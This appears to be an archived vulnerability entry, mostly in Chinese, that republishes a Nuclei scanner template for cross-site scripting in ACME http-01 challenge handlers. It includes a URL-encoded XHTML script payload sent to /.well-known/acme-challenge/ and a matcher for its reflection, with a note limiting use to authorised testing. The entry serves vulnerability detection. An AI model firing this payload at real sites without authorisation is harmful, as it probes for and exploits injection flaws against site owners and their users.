---
title: 'acme-xss: Let''s Encrypt - Cross-Site Scripting'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Let's Encrypt
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/acme-xss.yaml
biupoc_url: https://poc.biu.life/ti/DCfxziJfd1hoM7z9oamY2m5EU72Qqfu960ZhocNIbKbQMsC4p1oEp2Pp9WXZwEXosg0OR2bU5aWV_4JoF3PyLeeziZhbHQ
references:
- https://labs.detectify.com/2018/09/04/xss-using-quirky-implementations-of-acme-http-01/
- https://community.letsencrypt.org/t/xss-via-acme-implementations/72295
- https://www.acunetix.com/vulnerabilities/web/cross-site-scripting-in-http-01-acme-challenge-implementation/
- https://github.com/SumedhDawadi/Custom-Nuclei-Template/blob/master/acme-xss.yaml
- https://community.letsencrypt.org/t/is-well-known-acme-challenge-an-xss-risk/68349
- https://labs.detectify.com/security-guidance/xss-using-quirky-implementations-of-acme-http-01/
---

# acme-xss: Let's Encrypt - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DCfxziJfd1hoM7z9oamY2m5EU72Qqfu960ZhocNIbKbQMsC4p1oEp2Pp9WXZwEXosg0OR2bU5aWV_4JoF3PyLeeziZhbHQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Let's Encrypt
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Let's Encrypt contains a cross-site scripting vulnerability when using the the ACME protocol to issue SSL certificates.

## PoC

```yaml
id: acme-xss

info:
  name: Let's Encrypt - Cross-Site Scripting
  author: pdteam
  severity: high
  description: Let's Encrypt contains a cross-site scripting vulnerability when using the the ACME protocol to issue SSL certificates.
  reference:
    - https://www.mike-gualtieri.com/posts/chaining-remote-web-vulnerabilities-to-abuse-lets-encrypt
    - https://community.letsencrypt.org/t/xss-via-acme-implementations/72295
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N
    cvss-score: 7.2
    cwe-id: CWE-80
  metadata:
    max-request: 1
  tags: xss,acme,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/.well-known/acme-challenge/%3C%3fxml%20version=%221.0%22%3f%3E%3Cx:script%20xmlns:x=%22http://www.w3.org/1999/xhtml%22%3Ealert%28document.domain%26%23x29%3B%3C/x:script%3E'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "<?xml version=\"1.0\"?><x:script xmlns:x=\"http://www.w3.org/1999/xhtml\">alert(document.domain)</x:script>"

      - type: word
        words:
          - "/xml"
          - "/html"
# digest: 4b0a00483046022100e9ab335842544693117e1866a4cfb97a15ed5f6a2d931d97a275b71a4793d2cd0221008a935ff82b9ec710d569a1d06bba8cf27900059f4f66bb12449521e9acd2b438:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_acme-xss-let-s-encrypt-cross-site-scripting.yaml`](../../pocs/2025/2025_acme-xss-let-s-encrypt-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/acme-xss.yaml
- https://labs.detectify.com/2018/09/04/xss-using-quirky-implementations-of-acme-http-01/
- https://community.letsencrypt.org/t/xss-via-acme-implementations/72295
- https://www.acunetix.com/vulnerabilities/web/cross-site-scripting-in-http-01-acme-challenge-implementation/
- https://github.com/SumedhDawadi/Custom-Nuclei-Template/blob/master/acme-xss.yaml
- https://community.letsencrypt.org/t/is-well-known-acme-challenge-an-xss-risk/68349
- https://labs.detectify.com/security-guidance/xss-using-quirky-implementations-of-acme-http-01/
